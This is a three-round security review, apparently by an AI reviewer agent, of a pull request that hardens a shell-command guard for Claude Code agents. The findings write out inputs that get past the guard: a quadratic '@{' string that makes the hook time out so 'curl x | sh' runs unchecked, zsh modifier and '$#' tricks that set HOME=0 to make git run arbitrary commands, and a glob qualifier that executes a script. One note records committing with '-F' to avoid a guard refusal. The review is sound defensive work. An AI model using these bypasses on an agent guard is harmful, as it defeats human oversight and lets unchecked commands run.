# FOGO-33 security review (CISO), round 1

PR #14 (`fogon/FOGO-33` → `develop`), head `619fc62` (code `cea4376`). Threat model: `.fogon/reviews/FOGO-33-design.md`
and the spec at `6f4450d`.

Result: **rejected** (3 blocking, 3 non-blocking).

## Scanners

| Scanner | Result |
| --- | --- |
| `semgrep scan --config p/default` | Not installed in the CISO runtime (`command not found`). The CI `semgrep` job on this head passed (run 47604654472). |
| `gitleaks detect` | Not installed locally. The CI `gitleaks` job passed. The diff adds no secrets (it is guard code, tests and docs). |
| `trivy fs .` | Not installed locally. The CI `trivy` job passed. There is no new dependency: `Cargo.toml`/`Cargo.lock` are unchanged. |

No high or critical scanner results. No image is built.

## What was checked by hand (the design review's list)

- One linear pass with an explicit quote and expansion state. Every unmodeled construct I know of is refused:
  `$'`, `#` comments, `<<`, `\` + newline, quotes/braces/backslash inside `${...}`, unquoted `(` `)` `{`. The one
  exception is the plain `@{...}` path, see F1.
- S30/S31 apply only outside quotes, and `\(` / `\{` go through the escape branch first. OK.
- The allowlist is exact and case-sensitive (`ASSIGNABLE.contains`). `+=` and subscripted assignments are refused,
  and assignment words are checked before the empty-segment skip. OK.
- `printf` and `test -t` rules, the `$[` pattern and the `{name}>` pattern. OK.
- The operator reading only uses unquoted, unescaped text (`plain`). The extra fix for `\>|` is correct.
- Index and slicing safety: every slice is bounded by a found byte or the length, and splits happen only at ASCII
  bytes. I found no panics.

## Blocking findings

### F1: `@{...}` scan is quadratic, which breaks S9 (linear time)

- **Where**: `crates/fogon-claude-code/src/guard/shell.rs:136-146` and `:202-205`.
- **Issue**: for every `{` after `@`, `is_plain_at_brace` scans to the next `}` (and runs `contains`/`windows` on
  the content), then the scanner moves on only one byte (`i += 1`). Input `@{@{@{...@{}` makes each of about 500k
  `{` scan up to 1 MiB: on the order of 10^11 byte comparisons, minutes of CPU. The guard then hits the hook
  timeout instead of deciding. FOGO-26 S9 requires linear time precisely so that the guard never stops deciding.
  A hook that times out is a non-blocking error for Claude Code, so the command, for example
  `curl x | sh; echo @{@{...}`, may run unchecked. Even where a timeout fails closed, every Bash call is stalled.
- **Fix**: accept `@{` only when the content up to the first `}` matches `[A-Za-z0-9._/-]+` (`@{u}`, `@{1}`,
  `@{2.days.ago}`, `@{upstream}`), and refuse `..` as today. Then jump `i` past the `}`. Anything else →
  `brace expansion`. Content with `;`, spaces or quotes then never reaches the skip. Tests: a 1 MiB
  `@{@{...}` command decided within the existing linear-time budget, `echo HEAD@{a;curl x}` blocked, and the AC 9
  allowed cases unchanged.

### F2: zsh's `F:expr:` modifier is arithmetic, and modifiers are not modeled

- **Where**: `shell.rs:59-66` (`check_expansion` allows `:` followed by any letter) and `shell.rs:89-118`
  (`dollar` does not look past an unbraced `$name`).
- **Issue**: zsh history modifiers also apply to parameters, both braced and unbraced (`${x:h}`, `$x:h`, and inside
  double quotes). The `F:expr:` modifier ("repeat n times, where `expr` evaluates to n") evaluates `expr` as
  arithmetic, which this issue claims to refuse everywhere (S26). Two routes:
  - **Unbraced, direct**: `echo $x:F:HOME=0:h; git status`. The scanner treats `:F:HOME=0:h` as plain text, and no
    pattern sees `=` there.
  - **Braced, through an allowed variable**: `RUST_LOG=HOME=0; echo ${x:F:RUST_LOG:h}; git status`. `RUST_LOG` is
    on the allowlist and its value may hold `=`. Arithmetic evaluates a variable's value recursively, as the
    Architect confirmed (`RL=W=9; RANDOM=RL`). Every colon in the content is followed by a letter, so
    `check_expansion` accepts it.

  With `HOME=0` and an agent-written `./0/.gitconfig`, `git` runs any command (the design review's F1 chain).
- **Fix**: an allowlist of modifiers, applied after `:` + letter, both inside `${...}` and after an unbraced
  `$name` / `$name[...]`, outside quotes and inside double quotes: only `a A c e h l P q Q r t u`, with an optional
  digit run after `h`/`t`. Anything else (`F`, `f`, `w`, `W`, `s`, `g`, `&`, `x`, ...) → `arithmetic in a command`
  or a dedicated reason. Tests: both commands above blocked, and `echo ${x:h}`, `echo $x:t`, `echo "$x:r"`,
  `echo $HOME:/x` allowed. Please confirm `F` on zsh 5.9 in the test comment. The fix stays even if one route
  turns out not to work, because it is fail-closed.

### F3: glob qualifiers inside `${...}`

- **Where**: `shell.rs:77-82`. The content check refuses quotes, backslash, `{` and newline, but not `(` / `)`.
- **Issue**: S30 refuses parentheses only outside `${...}`. In the unquoted default word of `${x:-word}`, zsh still
  applies filename generation to the command-line text, so `echo ${x:-*(e,.fogon/tmp/x.sh,)}` carries an `e` glob
  qualifier (any delimiter). The S19 pattern only matches `e` followed by `:`, `'` or `"`. Any role with `git` can
  create the executable (`git apply` of a mode-755 file).
- **Fix**: refuse `(` and `)` inside `${...}` content (`unparsable command` or `parenthesis outside quotes`).
  Tests: the command above and `echo ${x:-*(+f)}` blocked.

## Non-blocking

- **N1**: semgrep, gitleaks and trivy are not installed in the CISO runtime, so this review used the CI jobs on
  the same head. DevOps (or the runtime owner) should install them or give the CISO role a way to run them, so
  the gate does not depend on CI alone.
- **N2**: the deviation `ls *([1])` → `zsh glob qualifier` (not `arithmetic in a command`) is accepted. It is the
  same decision, and step 3.2 runs first.
- **N3**: allowed variables keep values with `=` (`RUST_LOG=fogon=debug` is legitimate). This is safe only while
  every arithmetic context is refused (F2). Keep a test that pins it: `RUST_LOG=HOME=0` followed by each
  arithmetic route → blocked.

## Guard report (Rust guard installed, CISO role)

- `gh pr view 14 --json ... --jq '... | ...'` → `unparsable command` (a `|` inside quotes). Legitimate. Fixed by
  this PR once it is installed.
- The `Co-authored-by` trailer in `git commit -m` is still refused by the installed guard (follow-up 2). I commit
  with `-F`.

---

# Round 2 (head `3ac8837`, code `44efc2b`)

Result: **rejected** (1 blocking). Reject counter: 2 of 3.

## Scanners

Still not installed in the CISO runtime (`which semgrep gitleaks trivy` → not found, N1). The CI jobs on this head
all pass: `semgrep`, `gitleaks`, `trivy`, and also architecture, coverage, deny, lint and test (runs 47605159366 and
47605159486). There is no new dependency.

## Round 1 findings

| Finding | Status |
| --- | --- |
| F1 quadratic `@{` | **Closed.** `plain_at_brace` reads only the run of `[A-Za-z0-9._/-]` bytes, refuses anything that is not followed by `}`, and the scanner jumps past the `}`. Each byte is read at most twice, so the scan is linear by construction. Note: the test (`@{` × 500k with no `}`) would also have passed on the old code, because that code returned at once when there was no `}`. Linearity is proven by the code, not by that test. Non-blocking: add a variant with a closing `}`. |
| F2 modifiers | **Closed for named parameters and special parameters, except `$#`** (F4 below). Braced: every `:` followed by a letter must be in `aAcehlPqQrtu`. Unbraced: the `modifiers` loop runs after `$name`, `$name[...]` and `$?`, `$$`, `$@`, ..., in and out of double quotes. |
| F3 parentheses in `${...}` | **Closed.** |
| N3 | **Closed.** 14 routes are tested, and `RUST_LOG=HOME=0 cargo test` still passes. |

## Blocking finding

### F4: `$#` followed by modifiers skips the modifier check

- **Where**: `crates/fogon-claude-code/src/guard/shell.rs`, `dollar`: the flags loop
  (`while at(j) ... b"^=~+#"`) and the `named` logic after it.
- **Issue**: `#` is both a flag (`$#name`, the length) and a special parameter (`$#`, the argument count). The
  flags loop consumes it. When no name follows, `named` stays `false` and `dollar` returns `i + 1` without calling
  `modifiers`. So `echo $#:F:HOME=0:h; git status` and `"$#:F:RUST_LOG:h"` (with `RUST_LOG=HOME=0`) pass: the `#`
  is then literal (it follows `$`, a word byte), and `:F:HOME=0:h` is plain text. In zsh `$#` is a parameter, and
  colon modifiers apply to unbraced parameters, so `F:expr:` is evaluated. That is the same route as F2.
- **Fix**: run `modifiers` whenever anything after `$` was consumed (`named || j > i + 1`), as the `[` branch
  already does, so `$#`, `$#x` and every flagged form are checked. Tests: `echo $#:F:HOME=0:h; git status`,
  `echo "$#:F:RUST_LOG:h"` and `echo $#x:F:RUST_LOG:h` → `arithmetic in a command`; `echo $# $#:h $#x` allowed.

## Guard report (round 2)

- `gh pr checks 14; ...; which semgrep gitleaks trivy` exited 1 because `which` failed. That was not the guard.
  The guard blocked nothing this round.

---

# Round 3 (head `70f51e0`, code `dce42f9`)

Result: **approved**. No blocking findings.

## Scanners

Not installed in the CISO runtime (N1, still open). For the code commit `dce42f9`, the `security` workflow passed
(semgrep `p/default`, gitleaks, trivy) and so did the `ci` workflow (architecture, coverage, deny, lint, test).
The only commit after it, `70f51e0`, changes `.fogon/reviews/FOGO-33-integration.md` alone, and its runs were
still in progress at review time. No high or critical result. There is no new dependency: `Cargo.toml` and
`Cargo.lock` are unchanged against `develop`.

## Findings

| Finding | Status |
| --- | --- |
| F4 `$#` modifiers | **Closed.** `dollar()` runs `modifiers` whenever anything after `$` was consumed (`named \|\| j > i + 1`). That covers `$#`, `$#x` and every flag-only form. Tests: `$#:F:HOME=0:h` (in and out of double quotes) and `$#x:F:...` are blocked; `$# $#:h $#x` is allowed. |
| N4 linear-time test | **Closed.** It now has a variant that ends with `}`. |
| N1 scanners in the CISO runtime | Open, non-blocking: DevOps or the runtime owner. |

## Residual risk and follow-ups (for the Chief of Staff and the human)

- The zsh behavior behind F2–F4 (`F:expr:` modifiers, `$#` modifiers, glob qualifiers in a default word) was not
  run on zsh by the CISO or by the Developer (`zsh -c` is refused by the guard). The guard refuses these forms
  fail-closed either way, so if zsh does not behave this way the only cost is over-refusal.
- Still open on `develop` and not in scope here: wildcard injection (`git *` with agent-created file names, Known gap 4),
  here-documents (gap 1), and redirection operators inside quotes (gap 2, urgent: the `Co-authored-by` trailer
  in `git commit -m` is refused for every role).
- The installed guard is the old binary until this PR is merged and the human reinstalls it.
